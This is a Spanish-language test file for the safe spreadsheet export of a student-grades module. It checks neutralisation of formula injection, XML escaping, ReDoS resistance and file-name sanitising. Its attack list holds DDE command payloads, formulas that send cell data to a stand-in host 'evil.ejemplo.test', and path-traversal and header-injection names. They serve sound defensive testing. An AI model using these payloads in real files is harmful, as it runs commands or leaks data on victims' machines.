import { describe, expect, it } from 'vitest';
import { validarLibroExcel } from '../importacion/libro-excel';
import { extraer, leerDirectorio } from '../importacion/zip';
import { celdaCsv, celdaXlsx, filaCsv, pareceFormula, quitarCaracteresInvalidos } from './celdas-seguras';
import { crearLibroSeguro, MIME_XLSX, nombreArchivoSeguro, nombreHojaSeguro } from './libro-seguro';

// Exportación segura (T1203-A, amenaza T-04): ningún texto exportado puede convertirse en fórmula al abrir el archivo.

/** Textos que una hoja de cálculo podría ejecutar (OWASP CSV Injection y variantes). */
const ATAQUES = [
  '=1+1',
  '+1+1',
  '-1+1',
  '@SUM(1+1)',
  "=cmd|' /C calc'!A0",
  '=HYPERLINK("http://evil.ejemplo.test/?d="&A1,"Ver notas")',
  '=IMPORTXML("http://evil.ejemplo.test","//a")',
  '=WEBSERVICE("http://evil.ejemplo.test")',
  "@cmd|' /C notepad'!'A1'",
  '+cmd|\' /C calc\'!A0',
  '\t=1+1',
  '\r=1+1',
  '\n=1+1',
  ' =1+1',
  '＝1+1',
  '＋1+1',
  '-',
];

/** Textos normales que no se tocan. */
const NORMALES = ["María José O'Brien", 'Pérez-López', '2026-2027', 'Nota 8,5 (B+)', 'a=b', '1+1', 'Muñoz (retirado)'];

function partes(libro: Buffer): Map<string, string> {
  const entradas = leerDirectorio(libro, 50);
  return new Map(entradas.map((e) => [e.nombre, extraer(libro, e, 10_000_000).toString('utf8')]));
}

describe('pareceFormula', () => {
  it.each(ATAQUES)('detecta %j', (texto) => {
    expect(pareceFormula(texto)).toBe(true);
  });

  it.each(NORMALES)('no toca %j', (texto) => {
    expect(pareceFormula(texto)).toBe(false);
  });
});

describe('celdaCsv', () => {
  it.each(ATAQUES)('%j sale precedido de un apóstrofo', (texto) => {
    const celda = celdaCsv(texto);
    const contenido = celda.startsWith('"') ? celda.slice(1, -1).replace(/""/g, '"') : celda;

    expect(contenido.startsWith("'")).toBe(true);
  });

  it.each(NORMALES)('%j sale igual (entrecomillado solo si hace falta)', (texto) => {
    const celda = celdaCsv(texto);

    expect(celda.startsWith('"') ? celda.slice(1, -1).replace(/""/g, '"') : celda).toBe(texto);
  });

  it('entrecomilla separadores, comillas y saltos de línea', () => {
    expect(celdaCsv('Pérez, Ana')).toBe('"Pérez, Ana"');
    expect(celdaCsv('dijo "hola"')).toBe('"dijo ""hola"""');
    expect(celdaCsv('a;b', ';')).toBe('"a;b"');
    expect(celdaCsv('línea\nnueva')).toBe('"línea\nnueva"');
  });

  it('los números y las celdas vacías', () => {
    expect([celdaCsv(8.57), celdaCsv(-1), celdaCsv(0), celdaCsv(null), celdaCsv(undefined), celdaCsv(Number.NaN), celdaCsv(Number.POSITIVE_INFINITY)]).toEqual(['8.57', '-1', '0', '', '', '', '']);
  });

  it('una fila termina en CRLF', () => {
    expect(filaCsv(['=1+1', 'Ana', 9])).toBe("'=1+1,Ana,9\r\n");
  });
});

describe('celdaXlsx', () => {
  it('un número es número, nunca texto', () => {
    expect(celdaXlsx('B2', 8.57)).toBe('<c r="B2"><v>8.57</v></c>');
  });

  it('NaN, infinito, null y undefined dejan la celda vacía', () => {
    expect([celdaXlsx('A1', Number.NaN), celdaXlsx('A1', Number.NEGATIVE_INFINITY), celdaXlsx('A1', null), celdaXlsx('A1', undefined)]).toEqual(['', '', '', '']);
  });

  it.each(ATAQUES)('%j es texto en línea con estilo de texto literal, nunca fórmula', (texto) => {
    const celda = celdaXlsx('A1', texto);

    expect(celda).toMatch(/^<c r="A1" t="inlineStr" s="1">/);
    expect(celda).not.toMatch(/<f[\s>/]/);
  });

  it.each(NORMALES)('%j es texto en línea sin estilo especial', (texto) => {
    expect(celdaXlsx('A1', texto)).toMatch(/^<c r="A1" t="inlineStr"><is>/);
  });

  it('escapa el XML: no se puede cerrar la celda ni inyectar etiquetas', () => {
    const celda = celdaXlsx('A1', '</t></is></c><c><f>1+1</f></c><script>&"');

    expect(celda).not.toContain('<f>');
    expect(celda).toContain('&lt;/t&gt;&lt;/is&gt;&lt;/c&gt;&lt;c&gt;&lt;f&gt;1+1&lt;/f&gt;');
    expect(celda).toContain('&amp;&quot;');
  });

  it('quita los caracteres que XML no admite', () => {
    expect(quitarCaracteresInvalidos('A\u0000B\u0008C\u000bD\u001fE\ud800F￿G\tH\nI')).toBe('ABCDEFG\tH\nI');
  });
});

describe('crearLibroSeguro', () => {
  const filas = [['N.º', 'Estudiante', 'Nota final', 'Observación'], ...ATAQUES.map((texto, i) => [i + 1, texto, 7 + i / 10, i % 2 ? 'INCOMPLETA' : null])];
  const libro = crearLibroSeguro('Notas 8vo «A»', filas);
  const contenido = partes(libro);
  const hoja = contenido.get('xl/worksheets/sheet1.xml') as string;

  it('pasa los mismos controles que exigimos a un Excel subido (T1112-A): xlsx real, sin macros, vínculos, fórmulas ni DTD', () => {
    const validado = validarLibroExcel({ originalname: 'notas.xlsx', mimetype: MIME_XLSX, size: libro.length, buffer: libro });

    expect(validado.filasDeDatos).toBe(ATAQUES.length);
  });

  it('no tiene fórmulas, macros, vínculos externos, conexiones, hipervínculos ni DTD', () => {
    const nombres = [...contenido.keys()];
    const todo = [...contenido.values()].join('\n');

    expect(nombres.sort()).toEqual(['[Content_Types].xml', '_rels/.rels', 'xl/_rels/workbook.xml.rels', 'xl/styles.xml', 'xl/workbook.xml', 'xl/worksheets/sheet1.xml']);
    // Se buscan elementos y relaciones: el texto de los ataques (=HYPERLINK...) sí está, como texto
    const sinTextos = todo.replace(/<t xml:space="preserve">[^<]*<\/t>/g, '');
    expect(sinTextos).not.toMatch(/<(\w+:)?f[\s>/]/);
    expect(sinTextos).not.toMatch(/hyperlink|externalLink|connection|vbaProject|<!DOCTYPE|<!ENTITY|ddeLink/i);
  });

  it('cada ataque queda como texto literal (estilo quotePrefix) y conserva su contenido', () => {
    const celdas = [...hoja.matchAll(/<c r="B(\d+)" t="inlineStr"( s="1")?><is><t xml:space="preserve">([^<]*)<\/t>/g)];
    const decodificar = (t: string): string => t.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&amp;/g, '&');

    expect(celdas.slice(1).map((c) => decodificar(c[3]))).toEqual(ATAQUES);
    expect(celdas.slice(1).every((c) => c[2] === ' s="1"')).toBe(true);
    expect(contenido.get('xl/styles.xml')).toContain('quotePrefix="1"');
  });

  it('las notas son números', () => {
    expect(hoja).toContain('<c r="C2"><v>7</v></c>');
    expect(hoja).not.toMatch(/<c r="C\d+" t="inlineStr"><is><t xml:space="preserve">[\d.]+</);
  });

  it('el nombre de la hoja no rompe el libro', () => {
    expect(contenido.get('xl/workbook.xml')).toContain('name="Notas 8vo «A»"');
    expect(nombreHojaSeguro("'8vo/A: [notas]*?'")).toBe('8vo A   notas');
    expect(nombreHojaSeguro('x'.repeat(40))).toHaveLength(31);
    expect(nombreHojaSeguro('\u0000')).toBe('Hoja1');
  });
});

describe('sin expresiones regulares lentas (Sonar S8786, ReDoS)', () => {
  it('100 000 guiones, puntos o apóstrofos se procesan al instante', () => {
    const inicio = Date.now();

    expect(nombreArchivoSeguro('-.'.repeat(50_000))).toBe('exportacion.xlsx');
    expect(nombreArchivoSeguro(`${'-'.repeat(100_000)}a`)).toBe('a.xlsx');
    expect(nombreHojaSeguro("'".repeat(100_000))).toBe('Hoja1');
    expect(nombreHojaSeguro(`${"'".repeat(100_000)}x`)).toBe('x');
    expect(Date.now() - inicio).toBeLessThan(500);
  });
});

describe('nombreArchivoSeguro', () => {
  it.each([
    ['notas-Matemática-8vo A-T1', 'notas-Matematica-8vo-A-T1.xlsx'],
    ['../../etc/passwd', 'etc-passwd.xlsx'],
    ['notas"; filename="otro.exe', 'notas-filename-otro.exe.xlsx'],
    ['notas\r\nSet-Cookie: x=1', 'notas-Set-Cookie-x-1.xlsx'],
    ['', 'exportacion.xlsx'],
    ['%%%', 'exportacion.xlsx'],
  ])('%j → %j', (base, esperado) => {
    expect(nombreArchivoSeguro(base)).toBe(esperado);
  });
});
